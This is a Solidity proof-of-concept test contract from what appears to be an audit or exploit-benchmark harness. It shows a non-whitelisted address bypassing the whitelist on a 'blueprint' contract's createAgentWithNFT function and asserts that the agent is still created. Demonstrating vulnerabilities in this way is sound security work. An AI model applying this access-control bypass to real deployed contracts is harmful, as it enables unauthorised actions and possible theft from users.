// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(address(this), 1);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory url = "https://example.com";
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            pid, proposal, address(0), url, 1
        );

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertFalse(blueprint.isWhitelistUser(address(this)), "should not be whitelisted");
        assertTrue(blueprint.getLatestDeploymentRequestID(address(this)) != bytes32(0), "agent not created");
    }
}
